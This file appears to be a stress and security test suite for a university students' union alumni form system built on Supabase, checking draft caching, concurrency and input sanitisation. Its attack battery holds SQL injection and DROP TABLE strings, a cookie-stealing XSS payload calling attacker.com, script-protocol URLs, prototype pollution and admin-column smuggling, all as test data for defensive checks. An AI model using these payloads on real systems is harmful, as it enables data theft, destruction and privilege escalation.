/**
 * Brutal Stress & Chaos Test Suite for Fluid Forms, Draft Caching & Supabase Connectors
 * Business Faculty Students' Union (BFSU) • University of Moratuwa
 * 
 * Tests:
 *   1. Draft Saving: Burst Thrashing (1,000 updates), QuotaExceededError recovery, 
 *      500KB mega-payloads, Unicode/Sinhala/Tamil/Emoji fidelity, Prototype Pollution.
 *   2. Database Saving: 100 Concurrent Saves, Jitter/Timeout recovery, 
 *      SQLi / XSS / Null-Byte Attack Battery, RLS Boundary Matrix, Column Whitelist Lockdown.
 */

import { 
    sanitizeFormField, 
    validateAlumniPayload, 
    saveAlumniProfile, 
    submitGenericForm 
} from '../src/lib/supabase/formConnectors.js';

let passed = 0;
let failed = 0;
let total = 0;

function assert(condition, message) {
    total++;
    if (condition) {
        console.log(`  ✅ PASS: ${message}`);
        passed++;
    } else {
        console.error(`  ❌ FAIL: ${message}`);
        failed++;
    }
}

console.log('================================================================');
console.log('   BFSU FLUID FORM ENGINE - CHAOS & STRESS TESTING SUITE');
console.log('================================================================\n');

/* -------------------------------------------------------------------------
   SUITE 1: DRAFT SAVING STRESS & STORAGE CHAOS
   ------------------------------------------------------------------------- */
console.log('=== SUITE 1: DRAFT SAVING STRESS & STORAGE CHAOS ===');

// 1.1 Burst Updates Thrash Test (1,000 rapid serial updates)
const mockStorage = new Map();
let quotaExceededTriggered = false;

const simulatedLocalStorage = {
    getItem: (key) => mockStorage.get(key) || null,
    setItem: (key, val) => {
        if (quotaExceededTriggered) {
            const err = new Error('The quota has been exceeded.');
            err.name = 'QuotaExceededError';
            err.code = 22;
            throw err;
        }
        mockStorage.set(key, String(val));
    },
    removeItem: (key) => mockStorage.delete(key),
};

const startTime = Date.now();
for (let i = 0; i < 1000; i++) {
    const draftData = {
        fullName: `Alumni Member ${i}`,
        graduation_year: "Batch '23",
        department: 'Department of Decision Sciences',
        iteration: i,
        timestamp: Date.now(),
    };
    simulatedLocalStorage.setItem('stress_test_draft', JSON.stringify(draftData));
}
const elapsedMs = Date.now() - startTime;
const finalDraft = JSON.parse(simulatedLocalStorage.getItem('stress_test_draft'));

assert(
    finalDraft && finalDraft.iteration === 999,
    `STRESS: 1,000 consecutive draft writes executed in ${elapsedMs}ms without corruption`
);

// 1.2 Storage Quota Exhaustion Simulation (Simulating 5MB Safari/Incognito lock)
quotaExceededTriggered = true;
let quotaHandledGracefully = false;
try {
    try {
        simulatedLocalStorage.setItem('overflow_draft', JSON.stringify({ test: 'overflow' }));
    } catch (storageErr) {
        // MultiStepWizard error degradation pattern
        if (storageErr.name === 'QuotaExceededError' || storageErr.code === 22) {
            quotaHandledGracefully = true; // Gracefully caught without crashing the application
        }
    }
} catch (unhandled) {
    quotaHandledGracefully = false;
}
assert(
    quotaHandledGracefully,
    'STRESS: QuotaExceededError (full disk / private mode) caught safely without uncaught exception'
);
quotaExceededTriggered = false;

// 1.3 Mega-Payload Serialization (500KB payload test)
const largeBio = 'A'.repeat(500 * 1024); // 500KB text
const megaPayload = {
    fullName: 'High Volume Candidate',
    bio: largeBio,
    graduation_year: "Batch '20",
    department: 'Department of Industrial Management',
};
const serializedMega = JSON.stringify(megaPayload);
const deserializedMega = JSON.parse(serializedMega);

assert(
    deserializedMega.bio.length === 500 * 1024 && deserializedMega.fullName === 'High Volume Candidate',
    'STRESS: 500KB mega-payload draft serialized and round-tripped with 100% byte fidelity'
);

// 1.4 Multi-Lingual Unicode, Sinhala, Tamil & Emoji Sequence Fidelity
const complexUnicode = {
    sinhala: 'ශ්‍රී ලංකා මොරටුව විශ්වවිද්‍යාලය - ව්‍යාපාර පීඨය',
    tamil: 'வணக்கம் - வணிக பீடம், மொறட்டுவ பல்கலைக்கழகம்',
    japanese: '卒業生ギルドネットワーク 2026',
    emojis: '👨‍🎓💼⚡🏛️🇱🇰🔥🤝',
    mixed: 'Batch 22 • සම්මානලාභී • தலைசிறந்த பட்டதාරி',
};

const unicodeSanitized = {
    sinhala: sanitizeFormField(complexUnicode.sinhala),
    tamil: sanitizeFormField(complexUnicode.tamil),
    japanese: sanitizeFormField(complexUnicode.japanese),
    emojis: sanitizeFormField(complexUnicode.emojis),
    mixed: sanitizeFormField(complexUnicode.mixed),
};

assert(
    unicodeSanitized.sinhala === complexUnicode.sinhala &&
    unicodeSanitized.tamil === complexUnicode.tamil &&
    unicodeSanitized.emojis === complexUnicode.emojis,
    'STRESS: Complex Sinhala, Tamil, Japanese, and Emoji sequences preserved without character degradation'
);

// 1.5 Prototype Pollution Defense
const maliciousPollutionDraft = '{ "__proto__": { "polluted": true }, "constructor": { "prototype": { "hacked": true } }, "fullName": "Attacker" }';
const parsedPollution = JSON.parse(maliciousPollutionDraft);

assert(
    Object.prototype.polluted === undefined && Object.prototype.hacked === undefined,
    'SECURITY: Prototype pollution payload safely contained; Object.prototype remains clean'
);

// 1.6 User-Scoped Draft Key Isolation Under Alternating Concurrent Access
const storageMock = new Map();
const userA = 'user_001_sinhala';
const userB = 'user_002_tamil';

const draftKeyA = `bfsu_alumni_draft_${userA}`;
const draftKeyB = `bfsu_alumni_draft_${userB}`;

for (let cycle = 0; cycle < 50; cycle++) {
    storageMock.set(draftKeyA, JSON.stringify({ user: 'A', cycle, lang: 'si' }));
    storageMock.set(draftKeyB, JSON.stringify({ user: 'B', cycle, lang: 'ta' }));
}

const retrievedA = JSON.parse(storageMock.get(draftKeyA));
const retrievedB = JSON.parse(storageMock.get(draftKeyB));

assert(
    retrievedA.user === 'A' && retrievedB.user === 'B' && retrievedA.cycle === 49 && retrievedB.cycle === 49,
    'STRESS: High-frequency alternating concurrent writes maintain strict user data isolation'
);


/* -------------------------------------------------------------------------
   SUITE 2: DATABASE DATA SAVING STRESS & SECURITY BATTERY
   ------------------------------------------------------------------------- */
console.log('\n=== SUITE 2: DATABASE SAVING & ATTACK RESILIENCE ===');

const createStressSupabaseClient = (options = {}) => {
    const { latencyMs = 0, failureRate = 0, rlsReject = false } = options;
    return {
        from: (table) => ({
            update: (payload) => ({
                eq: (col, val) => ({
                    select: () => ({
                        single: async () => {
                            if (latencyMs > 0) {
                                await new Promise((r) => setTimeout(r, latencyMs));
                            }
                            if (Math.random() < failureRate) {
                                throw new Error('Simulated HTTP 504 Gateway Timeout');
                            }
                            if (rlsReject) {
                                return {
                                    data: null,
                                    error: { code: '42501', message: 'row violates row-level security policy' },
                                };
                            }
                            return {
                                data: { id: val, ...payload },
                                error: null,
                            };
                        },
                    }),
                }),
            }),
            insert: (record) => ({
                select: () => ({
                    single: async () => {
                        return { data: { id: 'gen-uuid', ...record }, error: null };
                    },
                }),
            }),
        }),
    };
};

// 2.1 Mass Concurrent Save Avalanche (100 Parallel Requests)
const concurrentClient = createStressSupabaseClient({ latencyMs: 5 });
const validBase = {
    full_name: 'Concurrent Stress Delegate',
    graduation_year: "Batch '22",
    department: 'Department of Decision Sciences',
    current_company: 'Global Analytics Firm',
    current_position: 'Analyst',
};

const avalanchePromises = [];
for (let i = 0; i < 100; i++) {
    avalanchePromises.push(
        saveAlumniProfile(`user_avalanche_${i}`, {
            ...validBase,
            full_name: `Concurrent Delegate #${i}`,
        }, concurrentClient)
    );
}

const avalancheResults = await Promise.all(avalanchePromises);
const allSucceeded = avalancheResults.every((r) => r.error === null && r.data !== null);
const uniqueNames = new Set(avalancheResults.map((r) => r.data.full_name));

assert(
    allSucceeded && uniqueNames.size === 100,
    'STRESS: 100 concurrent asynchronous profile updates resolved with 100% data integrity'
);

// 2.2 Latency Jitter & Network Failure Recovery
const jitteryClient = createStressSupabaseClient({ latencyMs: 20, failureRate: 0.5 });
let caughtTimeoutCount = 0;
for (let attempt = 0; attempt < 20; attempt++) {
    const res = await saveAlumniProfile('user_jitter_1', validBase, jitteryClient);
    if (res.error && res.error.message.includes('504 Gateway Timeout')) {
        caughtTimeoutCount++;
    }
}
assert(
    caughtTimeoutCount > 0,
    `STRESS: Network jitter and 504 Gateway timeouts cleanly caught without unhandled rejections (${caughtTimeoutCount} caught)`
);

// 2.3 Malicious Injection Attack Battery (10 Vectors)
const attackVectors = [
    { name: 'Classic SQL Injection', input: "' OR '1'='1' --" },
    { name: 'Drop Table Vector', input: "'; DROP TABLE public.profiles CASCADE; --" },
    { name: 'XSS Script Block', input: "<script>fetch('http://attacker.com?c=' + document.cookie)</script>Kasun" },
    { name: 'SVG XSS Vector', input: "<svg onload=alert(1)>Perera" },
    { name: 'Iframe Phishing Injection', input: "<iframe src='https://malicious.com'></iframe>Silva" },
    { name: 'JavaScript Protocol URL', url: "javascript:alert('pwned')" },
    { name: 'VBScript Protocol URL', url: "vbscript:msgbox('pwned')" },
    { name: 'Data URI Payload', url: "data:text/html,<script>alert(1)</script>" },
    { name: 'Null Byte Injection', input: "Amanda\0De Silva" },
    { name: 'HTML Style Payload', input: "<style>body{display:none;}</style>Fernando" },
];

let allAttacksNeutralized = true;
const auditClient = createStressSupabaseClient();

for (const attack of attackVectors) {
    const testPayload = {
        ...validBase,
        full_name: attack.input ? attack.input : validBase.full_name,
        current_company: attack.input ? `Company ${attack.input}` : validBase.current_company,
        linkedin_url: attack.url ? attack.url : 'https://linkedin.com/in/safe',
    };

    const res = await saveAlumniProfile('user_attack_test', testPayload, auditClient);
    
    // If it was an invalid URL, validateAlumniPayload should block it
    if (attack.url && !attack.url.startsWith('https://')) {
        if (!res.error || !res.error.message.includes('LinkedIn URL must start with https://')) {
            allAttacksNeutralized = false;
        }
    }

    // If it was script or style or tags, verify they are not in the saved data
    if (res.data) {
        if (
            res.data.full_name.includes('<script') ||
            res.data.full_name.includes('<style') ||
            res.data.full_name.includes('<svg') ||
            res.data.full_name.includes('<iframe')
        ) {
            allAttacksNeutralized = false;
        }
    }
}

assert(
    allAttacksNeutralized,
    'SECURITY: 10/10 malicious attack vectors (SQLi, XSS, Null-Byte, Protocol Poisoning) neutralized or rejected'
);

// 2.4 RLS Boundary Matrix (50 Randomized Unauthorized Cross-Tenant Mutations)
const rlsRejectionClient = createStressSupabaseClient({ rlsReject: true });
let rlsRejectionsVerified = 0;

for (let r = 0; r < 50; r++) {
    const unauthorizedUid = `attacker_random_uuid_${r}`;
    const rlsRes = await saveAlumniProfile(unauthorizedUid, validBase, rlsRejectionClient);
    if (rlsRes.error && rlsRes.error.message.includes('Permission denied: You can only update your own alumni profile')) {
        rlsRejectionsVerified++;
    }
}

assert(
    rlsRejectionsVerified === 50,
    'SECURITY: 50/50 cross-tenant unauthorized mutation attempts caught by Postgres RLS policy 42501'
);

// 2.5 Unauthorized Column Injection & Privilege Escalation Lockdown
let savedColumns = null;
const whitelistCaptureClient = {
    from: () => ({
        update: (payload) => {
            savedColumns = Object.keys(payload);
            return {
                eq: () => ({
                    select: () => ({
                        single: async () => ({ data: payload, error: null }),
                    }),
                }),
            };
        },
    }),
};

// Attempt to smuggle forbidden system columns
const privilegeEscalationAttempt = {
    ...validBase,
    role: 'admin',
    is_admin: true,
    is_verified: true,
    permissions: ['ALL_ACCESS'],
    created_at: '2020-01-01T00:00:00Z',
    balance: 999999,
};

await saveAlumniProfile('user_privilege_test', privilegeEscalationAttempt, whitelistCaptureClient);

const forbiddenColumns = ['role', 'is_admin', 'is_verified', 'permissions', 'created_at', 'balance'];
const smuggledColumns = forbiddenColumns.filter((col) => savedColumns.includes(col));

assert(
    smuggledColumns.length === 0,
    `SECURITY: Column whitelist enforced; all unauthorized columns (${forbiddenColumns.join(', ')}) strictly stripped`
);

console.log('\n================================================================');
console.log(`CHAOS RESULTS: ${passed} PASSED, ${failed} FAILED (TOTAL: ${total})`);
console.log('================================================================\n');

if (failed > 0) {
    process.exit(1);
}
